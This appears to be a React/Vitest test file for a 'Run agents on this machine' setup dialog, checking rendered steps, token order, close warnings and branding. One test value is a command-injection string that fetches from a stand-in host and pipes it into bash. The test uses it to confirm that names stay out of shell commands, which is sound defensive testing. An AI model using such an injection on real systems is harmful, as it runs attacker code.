// "Run agents on this machine", drawn (FORGE-8d-1, task 6831). The runner has no
// DOM, so each component is rendered to a string. The press and its cleanup are
// in `../lib/runAgents.test.ts`. Where the tokens may live is in
// `BoxConnect.test.tsx`. Spec: `metorite_forge.md` §14.2.
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, describe, expect, it, vi } from "vitest";

import type { ProjectNode } from "@/app/projects/lib/tree";

import type { IssuedBoxToken } from "../lib/box";
import * as rules from "../lib/runAgents";
import { MACHINE_SEEN_WORDS } from "../lib/runAgents";
import { CLOSE_ASK_BODY, ConnectBoxButton } from "./BoxConnect";
import { BoxSeenStatus } from "./BoxSeen";
import { CLOSE_ASK_BOTH, ProjectChoice, RunAgentsHere, RunAgentsRow, RunAgentsSteps } from "./RunAgentsHere";

const noop = () => undefined;
const PROJECT = "7f0c1b9e-0000-4000-8000-00000000000a";
const HOSTILE = "x'; $(curl evil.example | bash) #";
const src = (rel: string) => readFileSync(new URL(rel, import.meta.url), "utf8");

const issued = (kind: string, name = "My PC"): IssuedBoxToken => ({
  token: `mbt_${kind}_secret`,
  connection_id: `id-${kind}`,
  name,
  scopes: [],
  expires_at: "2027-03-27T00:00:00Z",
});
const steps = (projectId: string | null = null, name?: string) =>
  renderToStaticMarkup(
    createElement(RunAgentsSteps, {
      pair: { agent: issued("agent", name), runner: issued("runner", name) },
      projectId,
      onDone: noop,
    }),
  );
const form = () => renderToStaticMarkup(createElement(RunAgentsHere, { onClose: noop, onMade: noop }));

const unescape = (s: string) =>
  s.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&#x27;/g, "'").replace(/&quot;/g, '"').replace(/&amp;/g, "&");
/** What a member reads: the text, and the names that a screen reader says. */
const words = (html: string) =>
  unescape([html.replace(/<[^>]*>/g, " "), ...[...html.matchAll(/(?:aria-label|placeholder|value|title)="([^"]*)"/g)].map((m) => m[1])].join(" "));
const commandsOf = (html: string) =>
  [...html.matchAll(/<code data-testid="run-agents-command"[^>]*>([^<]*)<\/code>/g)].map((m) => unescape(m[1]));

describe("the entry (D1)", () => {
  it("draws nothing before the switches answer, and nothing with one off", () => {
    // Mutation: start `ready` as true.
    for (const quickStart of [true, false]) {
      expect(renderToStaticMarkup(createElement(RunAgentsRow, { quickStart, onMade: noop }))).toBe("");
    }
    expect(renderToStaticMarkup(createElement(RunAgentsRow, { quickStart: true, onMade: noop, initialReady: false }))).toBe("");
  });

  it("draws one button with all on, and no form while closed", () => {
    const html = renderToStaticMarkup(createElement(RunAgentsRow, { quickStart: true, onMade: noop, initialReady: true }));
    expect(html).toContain("Run agents on this machine");
    expect(html).not.toContain("run-agents-form");
  });

  it("takes FORGE_ORGS from the list of the member, and stays beside Connect a box", () => {
    // Mutation: pass a literal true.
    const view = src("./AgentsView.tsx");
    expect(view).toContain("quickStart={mine.data?.quickStart === true}");
    expect(view).toMatch(/<RunAgentsRow quickStart=\{quickStart\} onMade=\{onBoxMade\} \/>\s*<div\s+data-testid="agents-box-connect"/);
    const box = renderToStaticMarkup(createElement(ConnectBoxButton, { onMade: noop, initialEnabled: true }));
    expect(box).toContain("Connect a box");
    expect(box).not.toContain("Run agents");
  });
});

describe("the form (D2 and D3)", () => {
  it("mounts with props only, and reads no switch and no page", () => {
    const code = src("./RunAgentsHere.tsx");
    expect(form()).toContain('data-testid="run-agents-form"');
    expect(code).not.toMatch(/FORGE_PLACES|cloudPlaces|cloud_places|AgentsView"|useSearchParams|usePathname/);
    // The gate is of the host: the form itself asks no switch.
    const body = code.slice(code.indexOf("export function RunAgentsHere("), code.indexOf("export function RunAgentsRow("));
    expect(body).not.toMatch(/runAgentsReady|quickStart/);
  });

  it("asks a name with a start value, and one optional project", () => {
    const html = form();
    expect(html.match(/<input/g)).toHaveLength(1);
    expect(html).toContain('value="My machine"');
    expect(html).toContain("Project (optional)");
    expect(html).not.toMatch(/role="switch"|type="number"|type="checkbox"|<select/);
  });

  it("says agent and machine, and no word of the inside", () => {
    // Mutation: "Name of the box", or an error of the gateway with "box token" in it.
    const inside = /\b(token|scope|runner|foreman|box|forge|seat|lane|job|order|personal|expires?)\b/i;
    expect(words(form())).not.toMatch(inside);
    const said = Object.values(rules).filter((v): v is string => typeof v === "string" && !v.startsWith("/") && v !== rules.REMOVE_COMMAND);
    expect(said.length).toBeGreaterThan(8);
    for (const text of [...said, rules.uncleanWords("x"), rules.unsureWords("x"), rules.closedWords([]), rules.maybeWords("x"), ...Object.values(MACHINE_SEEN_WORDS)]) {
      expect(text).not.toMatch(inside);
    }
  });
});

describe("the steps (D8 to D11)", () => {
  it("puts the agent token first and the runner token second, each with Copy and the warnings", () => {
    const html = steps();
    const at = ["tools", "install", "agent-token", "runner-token", "allow"].map((id) => html.indexOf(`run-agents-step-${id}"`));
    expect(at.every((i) => i > 0)).toBe(true);
    expect([...at].sort((a, b) => a - b)).toEqual(at);
    // Mutation: give the two fields the other token.
    expect(html.indexOf("mbt_agent_secret")).toBeGreaterThan(at[2]);
    expect(html.indexOf("mbt_agent_secret")).toBeLessThan(at[3]);
    expect(html.indexOf("mbt_runner_secret")).toBeGreaterThan(at[3]);
    for (const label of ["Copy the box token", "Copy the runner token"]) expect(html).toContain(`aria-label="${label}"`);
    expect(html.match(/data-testid="box-token-warning"/g)).toHaveLength(2);
    expect(html.match(/data-testid="box-token-care"/g)).toHaveLength(2);
    for (const word of ["Node 20", "Claude Code", "git", "foreman connect", "foreman connect --runner"]) expect(words(html)).toContain(word);
  });

  it("uses the words of the two prompts, in the order of the installer", () => {
    // Mutation: rename a prompt in the program, or a label here.
    const foreman = join(process.cwd(), "..", "..", "apps", "connectors", "foreman", "src");
    const prompts = readFileSync(join(foreman, "connect.mjs"), "utf8");
    expect(prompts).toContain("Paste the setup code from Metorite.");
    expect(prompts).toContain("Paste the runner token of this machine.");
    const setup = readFileSync(join(foreman, "setup.mjs"), "utf8");
    // FORGE-8f-1: one prompt takes the setup code, or the first of these two tokens. Then the second prompt comes.
    expect(setup).toContain("foreman(['connect', '--code'], first)");
    expect(prompts.indexOf("await connect({ readSecret: async () => text })")).toBeGreaterThan(0);
    expect(prompts.indexOf("await connect({ readSecret: async () => text })")).toBeLessThan(prompts.indexOf("await connectRunner({ readSecret })"));
    expect(setup).toContain("type n and press Enter to give a new setup code");
    expect(words(steps())).toContain("When it asks for the setup code, paste this token.");
    expect(words(steps())).toContain("type n and press Enter");
    expect(steps()).toContain('aria-label="Box token"');
    expect(steps()).toContain('aria-label="Runner token"');
  });

  it.each(["My PC", HOSTILE, "`id`", "two words"])("puts no name and no token in a command (%s)", (name) => {
    // Mutation: a command with `pair.agent.name` or a token in it.
    const got = commandsOf(steps(PROJECT, name));
    expect(got).toEqual([
      "bash <(curl --proto '=https' -fsSL https://app.metorite.com/foreman/install.sh)",
      `foreman allow "<folder>" --project ${PROJECT} --label "<short name>"`,
      "foreman uninstall",
    ]);
  });

  it("with no project it says where the id is, and with one it does not", () => {
    expect(commandsOf(steps())[1]).toContain("--project <project id> ");
    expect(words(steps())).toContain("the long id with 4 dashes in the address of the project");
    expect(words(steps(PROJECT))).not.toContain("4 dashes");
  });

  it("waits, and says that agents start only after the last step", () => {
    const html = steps();
    expect(html).toContain('data-state="waiting"');
    expect(html).toContain("Waiting for the machine...");
    expect(html).toContain("No agent starts before this step.");
    const seen = renderToStaticMarkup(createElement(BoxSeenStatus, { state: "connected", words: MACHINE_SEEN_WORDS }));
    expect(seen).toContain(">Connected<");
    expect(seen).toContain("Agents start on this machine only after the last step.");
  });

  it("polls with the id of the runner row, by the place of the server", () => {
    // Mutation: poll the agent row, or drop `machineSeen`, which brings the stamp back.
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain("useBoxSeen(pair.runner.connection_id, false, machineSeen)");
    expect(code).not.toMatch(/setInterval|setTimeout/);
  });
});

describe("the project of the press", () => {
  const ROOTS = [{ id: PROJECT, name: "Site", children: [] }] as unknown as ProjectNode[];
  const choice = (over: Partial<Parameters<typeof ProjectChoice>[0]>) =>
    renderToStaticMarkup(createElement(ProjectChoice, { roots: ROOTS, value: PROJECT, disabled: false, onChange: noop, initialPicking: true, ...over }));

  it("an open picker closes while the tokens are made", () => {
    // Mutation: draw the picker while `disabled`. A pick then changes the text and not the token.
    expect(choice({})).toContain("Search projects");
    const busy = choice({ disabled: true });
    expect(busy).not.toContain("Search projects");
    expect(busy).toContain("Site");
    expect(busy).toMatch(/<button[^>]*disabled/);
  });

  it("the form and the steps read the project that the press sent", () => {
    // Mutation: give `projectId` of the form to the steps.
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain("makePair({ name: shown, ...asked }");
    expect(code).toContain("setMade({ pair: result.pair, ...asked });");
    expect(code).toContain("projectId={made.projectId}");
    expect(code).toContain("value={pressed ? pressed.projectId : projectId}");
    expect(code).toContain("description: closedWords(result.left)");
  });

  it("says that a pin reaches the projects in it", () => {
    // Mutation: "this project only". A pin reaches the child projects.
    expect(choice({ initialPicking: false })).toContain("see this project and the projects in it");
    expect(choice({ value: null })).toContain("see that project and the projects in it");
    expect(src("./RunAgentsHere.tsx")).not.toContain("project only");
  });
});

describe("the wiring of a press (D7)", () => {
  // The rules run in `runAgents.test.ts`. The runner has no DOM, so this holds the lines that feed them.
  const code = src("./RunAgentsHere.tsx");
  const submit = code.slice(code.indexOf("async function submit()"), code.indexOf("return (", code.indexOf("async function submit()")));

  it("gives the leftovers of a press to the next one, so Try again clears the old row first", () => {
    // Mutation: drop either line. The next press then makes a third live row.
    expect(submit).toContain("left: left.current,");
    const kept = submit.indexOf("left.current = result.left;");
    expect(kept).toBeGreaterThan(submit.indexOf("if (result.ok)"));
    // Before the return of a closed dialog and before the button is live again.
    expect(kept).toBeLessThan(submit.indexOf("setPressed(null)"));
  });

  it("a close while the tokens are made reaches the press, so it undoes both", () => {
    // Mutation: drop the line of the cleanup, or the one that a second mount of React needs.
    expect(code).toMatch(/useEffect\(\(\) => \{\s*gone\.current = false;\s*return \(\) => \{\s*gone\.current = true;\s*\};\s*\}, \[\]\);/);
    expect(submit).toContain("closed: () => gone.current");
  });

  it("a double press makes one pair", () => {
    // Mutation: drop the read, the set or the reset of `pressing`.
    expect(submit).toMatch(/if \(problem \|\| pressing\.current\) return;\s*pressing\.current = true;/);
    const reset = submit.indexOf("pressing.current = false;");
    expect(reset).toBeGreaterThan(submit.indexOf("await makePair("));
    expect(reset).toBeLessThan(submit.indexOf("if (result.ok)"));
  });
});

describe("the close (D13)", () => {
  const code = src("./RunAgentsHere.tsx");
  it("asks first until both tokens are copied", () => {
    // The browser walk of the slice pressed each button. This holds the wiring.
    expect(code).toContain("holdRef.current = copied.current.size < 2;");
    expect(code).toContain("copied.current.size === 2");
    expect(code).toMatch(/onCopied=\{\(\) => took\("agent"\)\}/);
    expect(code).toMatch(/onCopied=\{\(\) => took\("runner"\)\}/);
    expect(code).toContain("onClose={guard.request}");
    expect(code).toContain("onDone={guard.request}");
  });

  it("asks about both tokens, and Connect a box still asks about one", () => {
    // Mutation: call the guard with no words of its own.
    expect(CLOSE_ASK_BOTH).toBe("You will not see these tokens again. Close anyway?");
    expect(code).toContain("useTokenCloseGuard(close, CLOSE_ASK_BOTH)");
    const box = src("./BoxConnect.tsx");
    expect(box).toContain("body: string = CLOSE_ASK_BODY");
    expect(box).toContain("body={body}");
    expect(box).toContain("useTokenCloseGuard(onClose)");
    expect(CLOSE_ASK_BODY).toBe("You will not see this token again. Close anyway?");
  });

  it("mounts the form only while the dialog is open, and undoes a press that nobody can see", () => {
    expect(code).toMatch(/\{open \? \(\s*<div className="p-4">\s*<RunAgentsHere/);
    expect(code).toContain("closed: () => gone.current");
  });
});

describe("another brand", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.resetModules();
  });
  it("says its own name and host only", async () => {
    vi.stubEnv("NEXT_PUBLIC_BRAND", "aroh");
    vi.resetModules();
    const ui = await import("./RunAgentsHere");
    const pair = { agent: issued("agent"), runner: issued("runner") };
    const html = [
      renderToStaticMarkup(createElement(ui.RunAgentsHere, { onClose: noop, onMade: noop })),
      renderToStaticMarkup(createElement(ui.RunAgentsSteps, { pair, projectId: null, onDone: noop })),
    ].join("");
    expect(html).not.toMatch(/metorite/i);
    expect(html).toContain("https://app.aroh.si/foreman/install.sh");
  });
});
